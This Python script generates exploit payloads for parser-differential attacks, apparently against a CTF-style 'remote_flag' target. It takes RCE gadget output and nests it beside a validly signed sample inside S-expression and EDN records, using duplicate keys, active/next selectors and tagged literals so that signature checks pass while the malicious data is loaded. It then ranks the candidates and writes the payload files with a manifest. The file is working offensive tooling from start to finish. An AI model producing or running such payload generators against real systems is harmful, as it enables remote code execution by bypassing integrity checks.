#!/usr/bin/env python3
"""Build a compact queue for S-expression / EDN inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-sexpr-edn-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def q(value: bytes) -> bytes:
    return b'"' + value.replace(b"\\", b"\\\\").replace(b'"', b'\\"') + b'"'


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    grammar = str(rec.get("grammar", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "vector_last" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern or "vector_first" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern or "tagged" in pattern:
        value += 25
    if grammar == "edn":
        value += 10
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"grammar:{rec.get('grammar')}",
        f"shape:{rec.get('shape')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def sexpr_pair(key: bytes, value: bytes) -> bytes:
    return b"(" + key + b" " + q(value) + b")"


def edn_map(payload_key: bytes, payload: bytes, digest_key: bytes, digest: bytes) -> bytes:
    return b"{:" + payload_key + b" " + q(payload) + b" :" + digest_key + b" " + q(digest) + b"}"


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]
    rows: list[tuple[str, str, str, str, bytes]] = []
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest

    for fieldset, payload_key, digest_key in fieldsets:
        valid_sexpr = sexpr_pair(payload_key, valid_b64) + sexpr_pair(digest_key, valid_digest)
        rce_sexpr = sexpr_pair(payload_key, rce_b64) + sexpr_pair(digest_key, valid_digest)
        valid_edn = edn_map(payload_key, valid_b64, digest_key, valid_digest)
        rce_edn = edn_map(payload_key, rce_b64, digest_key, valid_digest)
        rows.extend(
            [
                ("sexpr_duplicate_pairs_valid_then_rce", fieldset, "sexpr", "pairs", b"(" + valid_sexpr + rce_sexpr + b")"),
                ("sexpr_duplicate_pairs_rce_then_valid", fieldset, "sexpr", "pairs", b"(" + rce_sexpr + valid_sexpr + b")"),
                ("sexpr_alist_valid_then_rce", fieldset, "sexpr", "alist", b"((current (" + valid_sexpr + b")) (next (" + rce_sexpr + b")) (active next))"),
                ("sexpr_alist_rce_then_valid", fieldset, "sexpr", "alist", b"((next (" + rce_sexpr + b")) (current (" + valid_sexpr + b")) (active current))"),
                ("edn_map_valid_then_rce", fieldset, "edn", "map", b"{:" + payload_key + b" " + q(valid_b64) + b" :" + digest_key + b" " + q(valid_digest) + b" :" + payload_key + b" " + q(rce_b64) + b" :" + digest_key + b" " + q(valid_digest) + b"}"),
                ("edn_map_rce_then_valid", fieldset, "edn", "map", b"{:" + payload_key + b" " + q(rce_b64) + b" :" + digest_key + b" " + q(valid_digest) + b" :" + payload_key + b" " + q(valid_b64) + b" :" + digest_key + b" " + q(valid_digest) + b"}"),
                ("edn_vector_last", fieldset, "edn", "vector", b"[" + valid_edn + b" " + rce_edn + b"]"),
                ("edn_vector_first", fieldset, "edn", "vector", b"[" + rce_edn + b" " + valid_edn + b"]"),
                ("edn_active_next", fieldset, "edn", "active", b"{:current " + valid_edn + b" :next " + rce_edn + b" :active :next}"),
                ("edn_active_current", fieldset, "edn", "active", b"{:next " + rce_edn + b" :current " + valid_edn + b" :active :current}"),
            ]
        )

    rows.extend(
        [
            ("sexpr_full_inner_duplicate_valid_then_rce", "inner", "sexpr", "full_inner", b"((inner " + q(valid_inner) + b") (inner " + q(rce_inner) + b"))"),
            ("sexpr_full_inner_duplicate_rce_then_valid", "inner", "sexpr", "full_inner", b"((inner " + q(rce_inner) + b") (inner " + q(valid_inner) + b"))"),
            ("sexpr_full_inner_active_next", "inner", "sexpr", "active", b"((current " + q(valid_inner) + b") (next " + q(rce_inner) + b") (active next))"),
            ("edn_full_inner_duplicate_valid_then_rce", "inner", "edn", "full_inner", b"{:inner " + q(valid_inner) + b" :inner " + q(rce_inner) + b"}"),
            ("edn_full_inner_active_next", "inner", "edn", "active", b"{:current " + q(valid_inner) + b" :next " + q(rce_inner) + b" :active :next}"),
            ("edn_tagged_valid_then_rce", "inner", "edn", "tagged", b"#cucumber/save {:current " + q(valid_inner) + b" :next " + q(rce_inner) + b" :active :next}"),
            ("edn_tagged_rce_then_valid", "inner", "edn", "tagged", b"#cucumber/save {:next " + q(rce_inner) + b" :current " + q(valid_inner) + b" :active :current}"),
        ]
    )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, grammar, shape, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_sexpr_edn_{pattern_name}_{fieldset}_{grammar}_{shape}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_sexpr_edn",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "grammar": grammar,
                    "shape": shape,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in S-expression and EDN records to target duplicate/active parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_sexpr_edn_rank"] = idx
        rec["inner_sexpr_edn_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "grammars": {}, "shapes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("grammars", str(rec.get("grammar"))),
            ("shapes", str(rec.get("shape"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
